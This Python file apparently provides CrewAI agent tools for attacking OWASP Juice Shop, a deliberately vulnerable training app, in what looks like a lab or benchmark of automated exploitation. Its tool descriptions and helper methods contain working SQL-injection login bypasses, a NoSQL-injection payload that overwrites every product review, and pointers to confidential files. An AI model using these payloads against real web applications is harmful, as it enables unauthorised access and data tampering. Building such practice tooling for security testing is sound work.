"""
Juice Shop Client
A unified client for all Juice Shop interactions with session persistence.
"""
import os
import re
import json
import requests
from typing import Type, Optional, Dict, Any, List
from pydantic import BaseModel, Field
from crewai.tools import BaseTool


class JuiceShopSession:
    """
    Singleton session manager for Juice Shop.
    Maintains login state and cookies across all requests.
    """
    _instance = None
    _session: requests.Session = None
    _auth_token: str = None
    _logged_in_as: str = None
    
    def __new__(cls):
        if cls._instance is None:
            cls._instance = super().__new__(cls)
            cls._session = requests.Session()
            cls._auth_token = None
            cls._logged_in_as = None
        return cls._instance
    
    @property
    def base_url(self) -> str:
        return os.environ.get("JUICE_SHOP_URL", "http://10.1.1.20:37136")
    
    @property
    def session(self) -> requests.Session:
        return self._session
    
    @property
    def is_logged_in(self) -> bool:
        return self._auth_token is not None
    
    @property
    def current_user(self) -> str:
        return self._logged_in_as
    
    def login(self, email: str, password: str) -> Dict[str, Any]:
        """Login to Juice Shop and store the token."""
        try:
            response = self._session.post(
                f"{self.base_url}/rest/user/login",
                json={"email": email, "password": password},
                headers={"Content-Type": "application/json"},
                timeout=30
            )
            
            if response.status_code == 200:
                data = response.json()
                if data.get("authentication"):
                    self._auth_token = data["authentication"]["token"]
                    self._logged_in_as = email
                    # Set auth header for future requests
                    self._session.headers.update({
                        "Authorization": f"Bearer {self._auth_token}"
                    })
                    return {"success": True, "user": email, "token": self._auth_token[:20] + "..."}
            
            return {"success": False, "error": f"Login failed: {response.text[:200]}"}
        except Exception as e:
            return {"success": False, "error": str(e)}
    
    def sql_injection_login(self, email_payload: str = "' OR 1=1--") -> Dict[str, Any]:
        """Login using SQL injection."""
        return self.login(email_payload, "anything")
    
    def get(self, path: str, **kwargs) -> requests.Response:
        """GET request with session."""
        url = f"{self.base_url}{path}" if not path.startswith("http") else path
        return self._session.get(url, timeout=30, **kwargs)
    
    def post(self, path: str, data: Any = None, json_data: Any = None, **kwargs) -> requests.Response:
        """POST request with session."""
        url = f"{self.base_url}{path}" if not path.startswith("http") else path
        return self._session.post(url, data=data, json=json_data, timeout=30, **kwargs)
    
    def put(self, path: str, data: Any = None, json_data: Any = None, **kwargs) -> requests.Response:
        """PUT request with session."""
        url = f"{self.base_url}{path}" if not path.startswith("http") else path
        return self._session.put(url, data=data, json=json_data, timeout=30, **kwargs)
    
    def patch(self, path: str, data: Any = None, json_data: Any = None, **kwargs) -> requests.Response:
        """PATCH request with session."""
        url = f"{self.base_url}{path}" if not path.startswith("http") else path
        return self._session.patch(url, data=data, json=json_data, timeout=30, **kwargs)
    
    def delete(self, path: str, **kwargs) -> requests.Response:
        """DELETE request with session."""
        url = f"{self.base_url}{path}" if not path.startswith("http") else path
        return self._session.delete(url, timeout=30, **kwargs)
    
    def get_captcha(self) -> Dict[str, Any]:
        """Get and solve a CAPTCHA."""
        try:
            response = self.get("/rest/captcha/")
            if response.status_code == 200:
                data = response.json()
                captcha_text = data.get("captcha", "")
                # Solve simple math
                answer = None
                try:
                    clean = captcha_text.strip()
                    if all(c in '0123456789+-*/ ' for c in clean):
                        answer = str(int(eval(clean)))
                except:
                    pass
                return {
                    "captchaId": data.get("captchaId"),
                    "captcha": captcha_text,
                    "answer": answer
                }
            return {"error": f"Failed to get captcha: {response.status_code}"}
        except Exception as e:
            return {"error": str(e)}
    
    def check_challenge_solved(self, challenge_key: str = None, challenge_name: str = None) -> Dict[str, Any]:
        """Check if a challenge is solved in Juice Shop."""
        try:
            response = self.get("/api/Challenges/")
            if response.status_code == 200:
                challenges = response.json().get("data", [])
                for c in challenges:
                    match = False
                    if challenge_key and c.get("key") == challenge_key:
                        match = True
                    elif challenge_name and challenge_name.lower() in c.get("name", "").lower():
                        match = True
                    
                    if match:
                        return {
                            "found": True,
                            "name": c.get("name"),
                            "key": c.get("key"),
                            "solved": c.get("solved", False),
                            "difficulty": c.get("difficulty")
                        }
                return {"found": False}
            return {"error": f"API error: {response.status_code}"}
        except Exception as e:
            return {"error": str(e)}
    
    def get_all_challenges_status(self) -> Dict[str, Any]:
        """Get status of all challenges."""
        try:
            response = self.get("/api/Challenges/")
            if response.status_code == 200:
                challenges = response.json().get("data", [])
                solved = [c for c in challenges if c.get("solved")]
                unsolved = [c for c in challenges if not c.get("solved")]
                return {
                    "total": len(challenges),
                    "solved": len(solved),
                    "unsolved": len(unsolved),
                    "solved_names": [c["name"] for c in solved],
                    "challenges": challenges
                }
            return {"error": f"API error: {response.status_code}"}
        except Exception as e:
            return {"error": str(e)}


# Singleton instance
_client = None

def get_juice_shop_client() -> JuiceShopSession:
    """Get the singleton Juice Shop client."""
    global _client
    if _client is None:
        _client = JuiceShopSession()
    return _client


# ============== TOOLS ==============

class HTTPRequestInput(BaseModel):
    """Input for HTTP request tool."""
    method: str = Field(..., description="HTTP method: GET, POST, PUT, PATCH, DELETE")
    path: str = Field(..., description="URL path (e.g., '/api/Users' or '/rest/products/1/reviews')")
    json_body: Optional[Dict[str, Any]] = Field(default=None, description="JSON body for POST/PUT/PATCH")
    headers: Optional[Dict[str, str]] = Field(default=None, description="Additional headers")


class JuiceShopHTTPTool(BaseTool):
    """
    Make HTTP requests to Juice Shop with automatic session handling.
    Supports GET, POST, PUT, PATCH, DELETE with JSON payloads.
    """
    name: str = "juice_shop_request"
    description: str = """
    Make HTTP requests to Juice Shop with automatic session/auth handling.
    
    Use this for:
    - GET: Access pages, APIs, files (e.g., /ftp/acquisitions.md, /api/Products)
    - POST: Create resources, submit forms, login
    - PUT/PATCH: Update resources, modify reviews
    - DELETE: Remove resources
    
    The session persists across calls - if you login, subsequent calls are authenticated.
    
    Examples:
    - GET /ftp/acquisitions.md - Access confidential file
    - GET /#/administration - Access admin section (needs login first)
    - POST /api/Feedbacks with json_body={"comment":"x","rating":0,"captchaId":1,"captcha":"5"}
    - PATCH /rest/products/reviews with json_body={"id":{"$ne":null},"message":"hacked"}
    """
    args_schema: Type[BaseModel] = HTTPRequestInput
    
    def _run(self, method: str, path: str, json_body: Dict = None, headers: Dict = None) -> str:
        client = get_juice_shop_client()
        
        try:
            method = method.upper()
            kwargs = {}
            if headers:
                kwargs["headers"] = headers
            
            if method == "GET":
                response = client.get(path, **kwargs)
            elif method == "POST":
                response = client.post(path, json_data=json_body, **kwargs)
            elif method == "PUT":
                response = client.put(path, json_data=json_body, **kwargs)
            elif method == "PATCH":
                response = client.patch(path, json_data=json_body, **kwargs)
            elif method == "DELETE":
                response = client.delete(path, **kwargs)
            else:
                return f"Error: Unknown method {method}"
            
            result = {
                "status_code": response.status_code,
                "url": response.url,
                "success": response.status_code in [200, 201, 204],
            }
            
            # Try to parse JSON response
            try:
                json_data = response.json()
                # Truncate large JSON arrays/objects
                json_str = json.dumps(json_data)
                if len(json_str) > 3000:
                    result["response"] = json_data
                    result["note"] = f"Response truncated (original size: {len(json_str)} chars). Use specific API endpoints for detailed data."
                    # If it's a list, keep only first few items
                    if isinstance(json_data, list) and len(json_data) > 10:
                        result["response"] = json_data[:10]
                        result["truncated_count"] = len(json_data) - 10
                else:
                    result["response"] = json_data
            except:
                # Return text preview for non-JSON (HTML, JS, etc.)
                text = response.text
                original_len = len(text)
                
                # Detect large HTML/JS files and truncate more aggressively
                if original_len > 2000:
                    # For HTML/JS, show first 1500 chars and note
                    preview = text[:1500]
                    result["response_preview"] = preview
                    result["note"] = f"Large response truncated (original: {original_len} chars). This appears to be HTML/JavaScript. For large files, use specific endpoints or tools."
                    result["content_type"] = "html/javascript"
                    result["original_size"] = original_len
                else:
                    result["response_preview"] = text
            
            return json.dumps(result, indent=2)
            
        except Exception as e:
            return json.dumps({"error": str(e)})


class LoginInput(BaseModel):
    """Input for login tool."""
    email: str = Field(..., description="Email or SQL injection payload (e.g., \"admin@juice-sh.op'--\")")
    password: str = Field(default="anything", description="Password (ignored for SQL injection)")


class JuiceShopLoginTool(BaseTool):
    """
    Login to Juice Shop. Supports normal login and SQL injection.
    Session persists for all subsequent requests.
    """
    name: str = "juice_shop_login"
    description: str = """
    Login to Juice Shop. The session persists for all subsequent requests.
    
    For SQL Injection login:
    - email: "admin@juice-sh.op'--" (bypasses password check)
    - email: "' OR 1=1--" (logs in as first user)
    
    For normal login:
    - email: "user@example.com"
    - password: "actual_password"
    
    After login, all juice_shop_request calls will be authenticated.
    """
    args_schema: Type[BaseModel] = LoginInput
    
    def _run(self, email: str, password: str = "anything") -> str:
        client = get_juice_shop_client()
        result = client.login(email, password)
        return json.dumps(result, indent=2)


class VerifyInput(BaseModel):
    """Input for verify challenge tool."""
    challenge_name: Optional[str] = Field(default=None, description="Challenge name to check")
    challenge_key: Optional[str] = Field(default=None, description="Challenge key (e.g., 'scoreboardChallenge')")


class VerifyChallengeSolvedTool(BaseTool):
    """
    Check if a challenge is solved in Juice Shop.
    This is the ONLY way to verify if your exploit worked.
    """
    name: str = "verify_challenge_solved"
    description: str = """
    Check if a challenge is solved by querying /api/Challenges.
    
    ALWAYS use this after attempting an exploit to verify success.
    
    Provide either:
    - challenge_name: Partial or full name (e.g., "Confidential Document")
    - challenge_key: Exact key (e.g., "directoryListingChallenge")
    
    Returns: {found: bool, solved: bool, name: str, key: str}
    """
    args_schema: Type[BaseModel] = VerifyInput
    
    def _run(self, challenge_name: str = None, challenge_key: str = None) -> str:
        client = get_juice_shop_client()
        result = client.check_challenge_solved(challenge_key=challenge_key, challenge_name=challenge_name)
        return json.dumps(result, indent=2)


class GetCaptchaTool(BaseTool):
    """Get and solve a CAPTCHA from Juice Shop."""
    name: str = "get_captcha"
    description: str = """
    Get a CAPTCHA from Juice Shop for endpoints that require it (like /api/Feedbacks).
    
    Returns: {captchaId: int, captcha: str (math problem), answer: str (solved)}
    
    Use the captchaId and answer in your request:
    POST /api/Feedbacks with {"comment":"x", "rating":0, "captchaId":1, "captcha":"5"}
    """
    
    def _run(self) -> str:
        client = get_juice_shop_client()
        result = client.get_captcha()
        return json.dumps(result, indent=2)


class GetStatusTool(BaseTool):
    """Get overall challenge status from Juice Shop."""
    name: str = "get_juice_shop_status"
    description: str = """
    Get the status of all challenges in Juice Shop.
    Shows which challenges are solved and which are still pending.
    
    Returns: {total: int, solved: int, unsolved: int, solved_names: [...]}
    """
    
    def _run(self) -> str:
        client = get_juice_shop_client()
        result = client.get_all_challenges_status()
        # Simplify output
        if "challenges" in result:
            del result["challenges"]  # Too verbose
        return json.dumps(result, indent=2)
